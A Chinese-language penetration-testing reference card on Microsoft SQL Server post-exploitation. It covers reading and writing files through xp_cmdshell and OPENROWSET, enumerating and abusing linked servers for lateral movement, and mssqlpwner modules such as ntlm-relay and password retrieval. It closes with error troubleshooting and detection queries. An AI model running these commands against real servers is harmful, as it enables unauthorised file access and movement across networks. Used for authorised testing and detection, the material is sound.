# MSSQL 文件读取与链接服务器（R-DB-17）

- 适用系统与版本：本文标签为「文档核对」。本机无 MSSQL 服务端与 `sqlcmd`（`raw/run3.txt:186-187`）；命令按 SQL Server 官方文档与 Impacket v0.13.1 `impacket-mssqlclient -h` 实际输出（2026-12-21）写成，未经服务端实测。
- 前提：已能连上 MSSQL 且有 `sysadmin`（或 `BULK INSERT`/`OPENROWSET`/`xp_cmdshell` 需要的权限）；见 [MSSQL连接.md](MSSQL连接.md)。
- 占位符：`<HOST>`、`<DOMAIN>`、`<USER>`、`<PASSWORD>`、`<PATH>`、`<LINKED_SERVER>`。
- 证据状态：文档核对。

## 文件读取面（文档核对）

```bash
# 1) xp_cmdshell 读文件：最直接，需要 xp_cmdshell 开启（见 MSSQL命令执行.md）
impacket-mssqlclient '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' -command "EXEC xp_cmdshell 'type C:\\Windows\\win.ini';"
# 2) OPENROWSET 批量读文本文件（需 Reconfigure / 权限；文件需在 SQL Server 可访问的路径下）
impacket-mssqlclient '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' -command "SELECT * FROM OPENROWSET(BULK 'C:\\Windows\\win.ini', SINGLE_CLOB) AS f;"
# 3) 写文件方向：xp_cmdshell 重定向
impacket-mssqlclient '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' -command "EXEC xp_cmdshell 'echo test > C:\\temp\\out.txt';"
```

- `OPENROWSET(BULK ...)` 是 SQL Server 读文件的官方方式，需要「批量操作管理」权限（`sysadmin` 或 `bulkadmin` 角色）且路径以 SQL Server 服务账户权限检查。
- 默认 `Ad Hoc Distributed Queries` 关闭；`OPENROWSET` 走 OLE DB 提供程序（如 `SQLNCLI`/`MSOLEDBSQL`）查询远程数据或 `Microsoft.ACE.OLEDB` 读 Excel——需要 `sp_configure 'Ad Hoc Distributed Queries', 1; RECONFIGURE;`。
- 文件内容读取受 SQL Server 服务账户权限限制：服务账户无权访问的文件路径读不出来（`Operating system error code 5(Access is denied.)`）。

## 链接服务器（文档核对）

```bash
# 枚举已有链接服务器、其提供程序与登录映射
impacket-mssqlclient '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' -command "EXEC sp_linkedservers; EXEC sp_helplinkedsrvlogin;"
# 查服务器角色与是否以自身/模拟身份
impacket-mssqlclient '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' -command "SELECT s.name AS linked, l.remote_name, l.uses_self_credential, l.local_principal FROM sys.linked_logins l JOIN sys.servers s ON s.server_id=l.server_id;"
# 通过链接服务器执行查询（四部分名：server.db.schema.table）
impacket-mssqlclient '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' -command "SELECT * FROM OPENQUERY(<LINKED_SERVER>, 'SELECT 1');"
# 是否允许数据访问与 OPENQUERY
impacket-mssqlclient '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' -command "SELECT name, data_source, provider FROM sys.servers;"
# 创建链接服务器（需要 sysadmin / ALTER ANY LINKED SERVER）
impacket-mssqlclient '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' -command "EXEC sp_addlinkedserver @server='X', @srvproduct='', @provider='SQLNCLI', @datasrc='<HOST>';"
```

`mssqlpwner` 内置链接链路枚举（已验证帮助输出，2026-12-21）：
```bash
mssqlpwner '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' enumerate
mssqlpwner '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' get-link-server-list
mssqlpwner '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' get-adsi-provider-list
mssqlpwner '<DOMAIN>/<USER>:<PASSWORD>@<HOST>' get-chain-list
```

`mssqlpwner` 的模块列表（`mssqlpwner -h` 实测）：`enumerate`、`set-chain`、`rev2self`、`get-rev2self-queries`、`get-chain-list`、`get-link-server-list`、`get-adsi-provider-list`、`set-link-server`、`exec`、`ntlm-relay`、`custom-asm`、`inject-custom-asm`、`direct-query`、`retrieve-password`、`interactive`、`brute`。判读：链接服务器是横向移动的跳板——`OPENQUERY` 到下一跳、`EXEC (...) AT <LINKED>` 直接在远程机器上执行 SQL（类似 RPC）；`USESELFCREDENTIAL` 为 1 时以当前登录身份出站。

## 失败输出与下一分支（文档核对）

- `Msg 15281: SQL Server blocked access to... 'OpenRowset/OpenDatasource'` → 需要 `sp_configure 'Ad Hoc Distributed Queries', 1; RECONFIGURE`。
- `Msg 4861: Cannot bulk load because the file "..." could not be opened` → 路径错或 SQL Server 服务账户无权读该文件。
- `Msg 7202: Could not find server '...' in sys.servers` → 链接服务器不存在或名字拼错（`sp_linkedservers` 确认）。
- `Msg 18456: Login failed for user`（经链接服务器）→ 登录映射/口令失败；看 `sp_helplinkedsrvlogin` 的 `uses_self_credential`。
- `Msg 15247: User does not have permission` → 缺 `sysadmin` 或 `ALTER ANY LINKED SERVER`。
- `The OLE DB provider "SQLNCLI11" for linked server ... reported an error` → 提供程序未注册或 64/32 位不匹配。

## 检测要点（可执行观测）

```sql
-- 已配置的链接服务器与登录映射（基线巡检）
SELECT s.server_id, s.name, s.product, s.provider, s.data_source FROM sys.servers s WHERE s.is_linked=1;
SELECT l.local_principal, l.remote_name, l.uses_self_credential FROM sys.linked_logins l;
-- 最近的分布式/批量查询错误可用系统视图与 ERRORLOG 查
SELECT * FROM sys.dm_exec_connections WHERE net_transport IS NOT NULL;
```

- 链接服务器提供程序与数据源外连会走网络（SQL Server 出站连接），可用 EDR 看 `sqlservr.exe` 的对外 TCP。
- `OPENROWSET(BULK ...)` 在 SQL Server 日志里以语句审计可见（SQL Server Audit 的 `SCHEMA_OBJECT_ACCESS_GROUP`）。
- SQL Server 默认跟踪/Extended Events 记录 `sp_addlinkedserver` 类配置变更与 `OPENQUERY` 期间的 `SQL:BatchCompleted`。

## 来源与许可

- 命令与选项来自 SQL Server 官方文档（`OPENROWSET`、`sp_linkedserver`、`sp_helplinkedsrvlogin`、`sys.servers`）与 Impacket v0.13.1 `impacket-mssqlclient -h`、`mssqlpwner -h` 实际输出（2026-12-21）；Impacket 为 BSD-3-Clause，mssqlpwner 见其仓库许可。
- 本卡无本机服务端实测，**标「文档核对」**。
